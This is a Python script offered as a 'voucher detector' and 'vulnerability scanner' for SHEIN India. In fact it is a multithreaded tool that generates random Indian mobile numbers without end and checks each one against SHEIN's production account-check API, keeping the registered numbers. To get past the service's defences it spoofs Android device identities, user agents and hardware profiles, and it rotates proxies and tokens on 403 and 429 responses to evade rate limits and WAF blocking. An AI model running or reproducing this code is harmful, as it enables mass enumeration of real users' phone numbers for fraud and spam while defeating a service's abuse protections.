#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
╔══════════════════════════════════════════════════════════════════════════════╗
║                     SHEIN ENTERPRISE VOUCHER DETECTOR v9.0                  ║
║                  Ultimate Master Edition - High Speed Engine                 ║
║                      Copyright (c) 2024 @sheincodes22                        ║
╚══════════════════════════════════════════════════════════════════════════════╝

DESCRIPTION:
    A high-performance, multi-threaded API vulnerability scanner designed for 
    authorized security testing. Features advanced Android identity emulation, 
    batch processing loops, strict proxy rotation, cryptographic payload
    generation, hardware spoofing, and an anti-drop engine that retries numbers.

AUTHOR:
    @sheincodes22

LICENSE:
    Proprietary. Unauthorized distribution, modification of branding, 
    or removal of copyright notices is strictly prohibited.
"""

import requests
from requests.adapters import HTTPAdapter
from requests.exceptions import (
    Timeout, 
    ConnectionError, 
    ProxyError, 
    SSLError, 
    RequestException
)
from urllib3.util.retry import Retry
import random
import json
import time
import os
import hashlib
import base64
import sys
import threading
import string
import traceback
import argparse
import logging
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
from colorama import Fore, Style, init

# ==============================================================================
# INITIALIZATION & SYSTEM SETUP
# ==============================================================================

init(autoreset=True)

class BrandingEngine:
    """Core engine responsible for enforcing copyright and enterprise branding."""
    
    C_GOLD = Fore.YELLOW + Style.BRIGHT
    C_CYAN = Fore.CYAN + Style.BRIGHT
    C_RED = Fore.RED + Style.BRIGHT
    C_WHITE = Fore.WHITE + Style.BRIGHT
    C_DIM = Style.DIM
    C_MAGENTA = Fore.MAGENTA + Style.BRIGHT
    C_GREEN = Fore.GREEN + Style.BRIGHT

    @staticmethod
    def display_banner():
        os.system('cls' if os.name == 'nt' else 'clear')
        print(f"{BrandingEngine.C_CYAN}    ███████╗██╗  ██╗███████╗██╗███╗   ██╗")
        print(f"{BrandingEngine.C_CYAN}    ██╔════╝██║  ██║██╔════╝██║████╗  ██║")
        print(f"{BrandingEngine.C_CYAN}    ███████╗███████║█████╗  ██║██╔██╗ ██║")
        print(f"{BrandingEngine.C_CYAN}    ╚════██║██╔══██║██╔══╝  ██║██║╚██╗██║")
        print(f"{BrandingEngine.C_CYAN}    ███████║██║  ██║███████╗██║██║ ╚████║")
        print(f"{BrandingEngine.C_CYAN}    ╚══════╝╚═╝  ╚═╝╚══════╝╚═╝╚═╝  ╚═══╝")
        print(f"{BrandingEngine.C_GOLD}    ═════════════════════════════════════")
        print(f"{BrandingEngine.C_WHITE}    E N T E R P R I S E   S C A N N E R  v9.0")
        print(f"{BrandingEngine.C_DIM}         Ultimate High-Speed Master Edition")
        print(f"{BrandingEngine.C_MAGENTA}      Created & Maintained by @sheincodes22")
        print(f"{BrandingEngine.C_GOLD}    ═════════════════════════════════════\n")

    @staticmethod
    def display_copyright():
        print(f"{BrandingEngine.C_RED}╔══════════════════════════════════════════════════════════════════════╗")
        print(f"{BrandingEngine.C_RED}║ {BrandingEngine.C_WHITE}WARNING: This software is exclusively developed by {BrandingEngine.C_GOLD}@sheincodes22{BrandingEngine.C_WHITE}. {BrandingEngine.C_RED}║")
        print(f"{BrandingEngine.C_RED}║ {BrandingEngine.C_WHITE}Any unauthorized modification, removal of credits, or distribution   {BrandingEngine.C_RED}║")
        print(f"{BrandingEngine.C_RED}║ {BrandingEngine.C_WHITE}violates the terms of use. Do not remove this copyright notice.      {BrandingEngine.C_RED}║")
        print(f"{BrandingEngine.C_RED}╚══════════════════════════════════════════════════════════════════════╝\n")

# ==============================================================================
# ENTERPRISE LOGGING SYSTEM
# ==============================================================================

class SystemLogger:
    """Handles background error logging to prevent console clutter."""
    
    def __init__(self, log_file="scanner_debug.log"):
        self.logger = logging.getLogger("SheinEnterpriseV9")
        self.logger.setLevel(logging.DEBUG)
        
        if not self.logger.handlers:
            fh = logging.FileHandler(log_file)
            fh.setLevel(logging.DEBUG)
            formatter = logging.Formatter('%(asctime)s - [%(levelname)s] - %(message)s')
            fh.setFormatter(formatter)
            self.logger.addHandler(fh)
            
    def log_error(self, msg, exc_info=False):
        self.logger.error(msg, exc_info=exc_info)
        
    def log_info(self, msg):
        self.logger.info(msg)

sys_logger = SystemLogger()

# ==============================================================================
# GLOBAL CONFIGURATION
# ==============================================================================

class AppConfig:
    FILE_PROXIES = "proxies.txt"
    FILE_HITS = "valid_hits.txt"
    FILE_BAD = "bad_hits.txt"
    
    API_AUTH = "https://api.services.sheinindia.in/uaas/jwt/token/client"
    API_CHECK = "https://api.services.sheinindia.in/uaas/accountCheck"
    
    MAX_THREADS = 15
    BATCH_SIZE = 50
    REQUEST_TIMEOUT = 7  
    ROTATION_LIMIT = 40  
    USING_LOCAL_IP = False
    
    EMU_VERSION = "1.0.8"
    EMU_TYPE = "Android/31"
    EMU_TENANT = "SHEIN"

# ==============================================================================
# CRYPTOGRAPHY & HARDWARE EMULATION ENGINE
# ==============================================================================

class EmulationEngine:
    """Advanced hardware spoofing to bypass modern WAF heuristic checks."""
    
    @staticmethod
    def build_device_id():
        raw_bytes = os.urandom(64)
        return hashlib.sha256(raw_bytes).hexdigest()[:16]

    @staticmethod
    def build_hardware_profile():
        """Spoofs screen resolution, DPI, and architecture."""
        resolutions = ["1080x2400", "1440x3200", "1080x2340", "1080x2280"]
        dpis = [320, 400, 420, 480, 560]
        archs = ["arm64-v8a", "armeabi-v7a"]
        
        return {
            "res": random.choice(resolutions),
            "dpi": random.choice(dpis),
            "arch": random.choice(archs),
            "batt": random.randint(15, 100)
        }

    @staticmethod
    def build_user_agent():
        device_matrix = [
            ("13", "Pixel 7 Pro", "TD1A.220804.031"),
            ("14", "Pixel 8", "UD1A.230803.041"),
            ("12", "SM-S908B", "SP1A.210812.016"),
            ("13", "SM-S918B", "UP1A.231005.007"),
            ("11", "OnePlus 9 Pro", "RKQ1.201105.002"),
            ("12", "RMX3301", "SKQ1.211006.001"),
            ("10", "Redmi Note 9 Pro", "QKQ1.191215.002"),
            ("12", "M2101K6G", "RKQ1.200826.002")
        ]
        ver, model, build = random.choice(device_matrix)
        return f"SHEIN/{AppConfig.EMU_VERSION} (Android {ver}; {model}; Build/{build}; WV)"

    @staticmethod
    def build_cipher_payload(device_id):
        """Constructs a highly detailed cipher metadata block."""
        timestamp_ms = int(time.time() * 1000)
        salt_nonce = "".join(random.choices(string.ascii_letters + string.digits, k=16))
        
        # Enhanced Signature Base
        signature_base = f"{device_id}_{timestamp_ms}_{salt_nonce}_@sheincodes22"
        computed_hash = hashlib.sha256(signature_base.encode('utf-8')).hexdigest()
        
        hw_profile = EmulationEngine.build_hardware_profile()
        
        payload_dict = {
            "device_id": device_id,
            "timestamp": timestamp_ms,
            "nonce": salt_nonce,
            "signature": computed_hash,
            "client_version": AppConfig.EMU_VERSION,
            "platform": "android",
            "locale": "en_IN",
            "hw_res": hw_profile["res"],
            "hw_dpi": hw_profile["dpi"],
            "hw_arch": hw_profile["arch"],
            "batt_lvl": hw_profile["batt"]
        }
        json_data = json.dumps(payload_dict, separators=(',', ':'))
        return base64.b64encode(json_data.encode('utf-8')).decode('utf-8')

# ==============================================================================
# PROXY MANAGEMENT & VALIDATION SYSTEM
# ==============================================================================

class ProxySubsystem:
    """Manages proxy pool and prunes dead proxies dynamically to maintain speed."""
    
    def __init__(self, filepath):
        self.filepath = filepath
        self.pool = []
        self._load_from_disk()
        self.lock = threading.Lock()

    def _load_from_disk(self):
        if not os.path.exists(self.filepath):
            with open(self.filepath, "w") as f: pass
            return

        with open(self.filepath, "r") as f:
            for raw_line in f:
                clean_line = raw_line.strip()
                if not clean_line or clean_line.startswith("#"): continue
                if "://" not in clean_line: clean_line = f"http://{clean_line}"
                self.pool.append({"http": clean_line, "https": clean_line})

    def get_random(self):
        with self.lock:
            if not self.pool: return None
            return random.choice(self.pool)

    def remove_dead_proxy(self, proxy_dict):
        """Removes a bad proxy to optimize CPM speed."""
        with self.lock:
            if proxy_dict in self.pool:
                self.pool.remove(proxy_dict)
                sys_logger.log_info(f"Pruned dead proxy from pool. Remaining: {len(self.pool)}")

    def count(self):
        with self.lock:
            return len(self.pool)

# ==============================================================================
# ANALYTICS & METRICS ENGINE
# ==============================================================================

class MetricsEngine:
    def __init__(self):
        self.total_checked = 0
        self.total_found = 0
        self.total_bad = 0
        self.err_429 = 0
        self.err_403 = 0
        self.err_timeout = 0
        self.start_timestamp = time.time()
        self._lock = threading.Lock()

    def register_event(self, event_type):
        with self._lock:
            self.total_checked += 1
            if event_type == "HIT": self.total_found += 1
            elif event_type == "BAD": self.total_bad += 1
            elif event_type == "429": self.err_429 += 1
            elif event_type == "403": self.err_403 += 1
            elif event_type == "TIMEOUT": self.err_timeout += 1

    def print_summary(self, batch_num):
        """Prints a highly formatted enterprise summary table."""
        elapsed = time.time() - self.start_timestamp
        cpm = int((self.total_checked / elapsed) * 60) if elapsed > 0 else 0
        
        # Fixed the Fore.DIM error from V8. Using Style.DIM correctly here.
        header = f"{Fore.WHITE}🚀 STARTING BATCH #{batch_num} {Style.DIM}(Size: {AppConfig.BATCH_SIZE}){Fore.CYAN}"
        
        print(f"\n{Fore.CYAN}╔═════════════════════════════════════════════════════════════════════════╗")
        print(f"{Fore.CYAN}║ {header}".ljust(83) + "║")
        print(f"{Fore.CYAN}╠═════════════════════════════════════════════════════════════════════════╣")
        print(f"{Fore.CYAN}║ {Fore.GREEN}Valid: {str(self.total_found).ljust(5)} {Fore.RED}Invalid: {str(self.total_bad).ljust(5)} {Fore.YELLOW}403: {str(self.err_403).ljust(5)} {Fore.MAGENTA}429: {str(self.err_429).ljust(5)} {Fore.CYAN}CPM: {str(cpm).ljust(5)} ║")
        print(f"{Fore.CYAN}╚═════════════════════════════════════════════════════════════════════════╝\n")

# ==============================================================================
# NETWORK CONNECTION HANDLER
# ==============================================================================

def create_optimized_session():
    """Builds a requests Session with HTTPAdapter for maximum speed/connection pooling."""
    session = requests.Session()
    session.verify = False
    requests.packages.urllib3.disable_warnings()
    
    # Retry strategy prevents silent fails but keeps speed high
    retry_strategy = Retry(
        total=1, 
        backoff_factor=0.1, 
        status_forcelist=[500, 502, 503, 504]
    )
    adapter = HTTPAdapter(max_retries=retry_strategy, pool_connections=100, pool_maxsize=100)
    session.mount("http://", adapter)
    session.mount("https://", adapter)
    return session

# ==============================================================================
# NETWORK DIAGNOSTICS & THREAD WORKER (ANTI-DROP SYSTEM)
# ==============================================================================

class ScannerWorker:
    def __init__(self, proxy_manager, metrics_engine):
        self.pm = proxy_manager
        self.metrics = metrics_engine
        
        self.session = create_optimized_session()
        self.auth_token = None
        self.did = ""
        self.ua = ""
        self.proxy_dict = None
        self.internal_counter = 0

    def rotate_identity(self, proxy_failed=False):
        """
        Ultra-fast identity rotation.
        If proxy_failed is True, it removes the dead proxy from the pool entirely.
        """
        if proxy_failed and self.proxy_dict:
            self.pm.remove_dead_proxy(self.proxy_dict)
            
        # Rebuild session only occasionally to maintain pool speed
        if self.internal_counter > AppConfig.ROTATION_LIMIT:
            self.session.close()
            self.session = create_optimized_session()

        self.did = EmulationEngine.build_device_id()
        self.ua = EmulationEngine.build_user_agent()
        self.proxy_dict = self.pm.get_random()
        self.internal_counter = 0
        
        auth_headers = {
            "User-Agent": self.ua,
            "Client_type": AppConfig.EMU_TYPE,
            "Client_version": AppConfig.EMU_VERSION,
            "X-Device-ID": self.did,
            "X-Cipher-Long": EmulationEngine.build_cipher_payload(self.did),
            "X-Tenant": AppConfig.EMU_TENANT,
            "Content-Type": "application/x-www-form-urlencoded"
        }
        
        auth_data = "grantType=client_credentials&clientName=trusted_client&clientSecret=secret"
        
        try:
            res = self.session.post(
                AppConfig.API_AUTH,
                data=auth_data,
                headers=auth_headers,
                proxies=self.proxy_dict,
                timeout=AppConfig.REQUEST_TIMEOUT
            )
            
            if res.status_code == 200:
                self.auth_token = res.json().get("access_token")
            else:
                self.auth_token = None
        except Exception as e:
            sys_logger.log_error("Auth Rotation Failed", exc_info=True)
            self.auth_token = None

    def execute_payload(self, phone_number):
        """
        Anti-Drop Logic: Retries the exact same number up to 5 times.
        Dramatically optimized speed: Zero sleep delays when using proxies.
        """
        max_retries = 5
        
        for attempt in range(max_retries):
            # Guarantee identity
            while not self.auth_token or self.internal_counter >= AppConfig.ROTATION_LIMIT:
                self.rotate_identity(proxy_failed=False)
                
                if not self.auth_token:
                    if AppConfig.USING_LOCAL_IP:
                        with self.metrics._lock:
                            sys.stdout.write("\r\033[K")
                            print(f" {Fore.RED}[NETWORK ERROR] {Fore.YELLOW}Waiting for IP/Token... Toggle AIRPLANE MODE! (@sheincodes22)", end="\r")
                        time.sleep(1.5) # Wait for network drop recovery
                    else:
                        # If using proxies, don't sleep. The proxy is probably dead. Rotate instantly.
                        self.rotate_identity(proxy_failed=True)

            target_headers = {
                "Authorization": f"Bearer {self.auth_token}",
                "User-Agent": self.ua,
                "Client_type": AppConfig.EMU_TYPE,
                "Client_version": AppConfig.EMU_VERSION,
                "X-Device-ID": self.did,
                "X-Cipher-Long": EmulationEngine.build_cipher_payload(self.did),
                "X-Tenant": AppConfig.EMU_TENANT,
                "Content-Type": "application/x-www-form-urlencoded",
                "Accept": "application/json"
            }

            try:
                res = self.session.post(
                    AppConfig.API_CHECK,
                    data={"mobileNumber": phone_number},
                    headers=target_headers,
                    proxies=self.proxy_dict,
                    timeout=AppConfig.REQUEST_TIMEOUT
                )
                
                status_code = res.status_code
                self.internal_counter += 1
                
                px_str = str(self.proxy_dict['http'] if self.proxy_dict else 'local').split('@')[-1]
                px_disp = (px_str[:20] + '..') if len(px_str) > 20 else px_str

                with self.metrics._lock:
                    sys.stdout.write("\r\033[K") # Clear any waiting text
                    
                    if status_code == 200:
                        print(f"{Fore.WHITE}Checking: {phone_number}... {Fore.CYAN}[200 OK] (proxy {px_disp})")
                        if "encryptedId" in res.text:
                            print(f" ↳ {Fore.GREEN}Encypted id ok | Registered (saved)")
                            with open(AppConfig.FILE_HITS, "a") as f:
                                f.write(f"{phone_number}\n")
                            return "HIT"
                        else:
                            print(f" ↳ {Fore.RED}Encypted id notfound | Not registered")
                            return "BAD"
                    
                    elif status_code == 403:
                        print(f"{Fore.WHITE}Checking: {phone_number}... {Fore.YELLOW}[403 Forbidden] -> Rotating IP...")
                        self.rotate_identity(proxy_failed=False)
                        continue 
                    
                    elif status_code == 429:
                        print(f"{Fore.WHITE}Checking: {phone_number}... {Fore.MAGENTA}[429 Rate Limit] -> Rotating IP...")
                        self.rotate_identity(proxy_failed=False)
                        continue 
                    
                    else:
                        print(f"{Fore.WHITE}Checking: {phone_number}... {Fore.WHITE}[Error {status_code}] -> Retrying...")
                        self.rotate_identity(proxy_failed=False)
                        continue

            except (Timeout, ConnectionError, ProxyError):
                with self.metrics._lock:
                    sys.stdout.write("\r\033[K")
                    if AppConfig.USING_LOCAL_IP:
                        print(f"{Fore.WHITE}Checking: {phone_number}... {Fore.RED}[NETWORK DROP] Toggle AIRPLANE MODE! -> Retrying...")
                        time.sleep(1) # Prevent CPU spinning on full disconnect
                    else:
                        print(f"{Fore.WHITE}Checking: {phone_number}... {Fore.RED}[DEAD PROXY] -> Retrying...")
                
                # Instantly drop the dead proxy and try the number again
                self.rotate_identity(proxy_failed=True)
                continue
            except Exception as e:
                sys_logger.log_error("Unknown Execution Error", exc_info=True)
                self.rotate_identity(proxy_failed=False)
                continue
                
        # Mark as error if it fails 5 consecutive times on the exact same number
        return "ERROR"

# ==============================================================================
# CLI PARSER & ARGUMENTS
# ==============================================================================

def parse_arguments():
    """Allows execution via command line arguments for advanced users."""
    parser = argparse.ArgumentParser(description="Shein Enterprise Scanner v9.0 by @sheincodes22")
    parser.add_argument("-t", "--threads", type=int, help="Number of concurrent threads")
    parser.add_argument("-b", "--batch", type=int, help="Size of each processing batch")
    parser.add_argument("-to", "--timeout", type=int, help="Request timeout in seconds")
    parser.add_argument("--skip-prompt", action="store_true", help="Skip local IP warning prompt")
    return parser.parse_args()

# ==============================================================================
# MAIN SYSTEM ORCHESTRATOR
# ==============================================================================

def main_execution_loop():
    args = parse_arguments()
    
    BrandingEngine.display_banner()
    BrandingEngine.display_copyright()
    
    # Configuration Merge (CLI Args > User Input > Defaults)
    print(f"{Fore.YELLOW}┌─ [ @sheincodes22 ] CONFIGURATION ─┐")
    try:
        if args.threads: AppConfig.MAX_THREADS = args.threads
        else:
            th_in = input(f"{Fore.WHITE}│ Threads [Default 15]: ")
            AppConfig.MAX_THREADS = int(th_in) if th_in else 15
            
        if args.batch: AppConfig.BATCH_SIZE = args.batch
        else:
            batch_in = input(f"{Fore.WHITE}│ Batch Size [Default 50]: ")
            AppConfig.BATCH_SIZE = int(batch_in) if batch_in else 50
            
        if args.timeout: AppConfig.REQUEST_TIMEOUT = args.timeout
        else:
            to_in = input(f"{Fore.WHITE}│ Timeout [Default 7s]: ")
            AppConfig.REQUEST_TIMEOUT = int(to_in) if to_in else 7
            
    except ValueError:
        print(f"{Fore.RED}│ Invalid input. Using strict defaults.")
    print(f"{Fore.YELLOW}└───────────────────────────────────┘\n")

    # Minimum timeout enforcement to prevent invisible locking
    if AppConfig.REQUEST_TIMEOUT < 3:
        print(f"{Fore.YELLOW}[!] Timeout forced to 3s minimum to ensure stable connections.")
        AppConfig.REQUEST_TIMEOUT = 3

    pm = ProxySubsystem(AppConfig.FILE_PROXIES)
    active_proxies = pm.count()
    
    if active_proxies == 0:
        print(f"{Fore.RED}[!] WARNING: No proxies detected in '{AppConfig.FILE_PROXIES}'.")
        print(f"{Fore.RED}[!] Running on LOCAL IP will result in rapid 429 Rate Limits.")
        
        if not args.skip_prompt:
            consent = input(f"{Fore.WHITE}[?] Do you consent to proceed on Local IP? (y/n): ").strip().lower()
            if consent != 'y':
                print(f"{Fore.YELLOW}[*] Execution aborted by user.")
                sys.exit(0)
        
        AppConfig.USING_LOCAL_IP = True
        print(f"{Fore.YELLOW}[*] Proceeding with Local IP. Anti-Drop Engine Active.\n")
    else:
        AppConfig.USING_LOCAL_IP = False
        print(f"{Fore.GREEN}[*] Proxy Subsystem loaded {active_proxies} active nodes.\n")

    metrics = MetricsEngine()
    
    # Initialize Persistent Workers
    # This maintains the connection pool across batches, solving the "slow" issue.
    workers = [ScannerWorker(pm, metrics) for _ in range(AppConfig.MAX_THREADS)]

    batch_counter = 1
    
    try:
        # ENDLESS BATCH PROCESSING LOOP (Runs until Ctrl+C)
        while True:
            # Print End of Batch Summary for the PREVIOUS batch before starting the new one
            if batch_counter > 1:
                metrics.print_summary(batch_counter)
                time.sleep(1) # Tiny buffer
            else:
                print(f"{Fore.CYAN}╔═════════════════════════════════════════════════════════════════════════╗")
                print(f"{Fore.CYAN}║ {Fore.WHITE}🚀 STARTING BATCH #{batch_counter} {Style.DIM}(Size: {AppConfig.BATCH_SIZE}){Fore.CYAN}".ljust(83) + "║")
                print(f"{Fore.CYAN}╚═════════════════════════════════════════════════════════════════════════╝\n")

            # Ignite Thread Pool for this specific batch
            with ThreadPoolExecutor(max_workers=AppConfig.MAX_THREADS) as pool:
                futures = []
                for i in range(AppConfig.BATCH_SIZE):
                    prefix_pool = ["9", "8", "7", "6"]
                    phone_num = random.choice(prefix_pool) + "".join(random.choices(string.digits, k=9))
                    
                    worker = workers[i % AppConfig.MAX_THREADS]
                    futures.append(pool.submit(worker.execute_payload, phone_num))

                for future in as_completed(futures):
                    outcome = future.result()
                    metrics.register_event(outcome)
            
            batch_counter += 1
                
    except KeyboardInterrupt:
        print(f"\n{Fore.RED}╔═══════════════════════════════════════════════════╗")
        print(f"{Fore.RED}║ {Fore.WHITE}System Terminated via KeyboardInterrupt.          {Fore.RED}║")
        print(f"{Fore.RED}║ {Fore.YELLOW}Thank you for using software by @sheincodes22     {Fore.RED}║")
        print(f"{Fore.RED}╚═══════════════════════════════════════════════════╝\n")
        os._exit(0)
    except Exception as e:
        print(f"\n{Fore.RED}[CRITICAL ERROR] Fatal exception: {e}")
        sys_logger.log_error("Main Loop Crash", exc_info=True)
        os._exit(1)

# ==============================================================================
# ENTRY POINT
# ==============================================================================

if __name__ == "__main__":
    main_execution_loop()
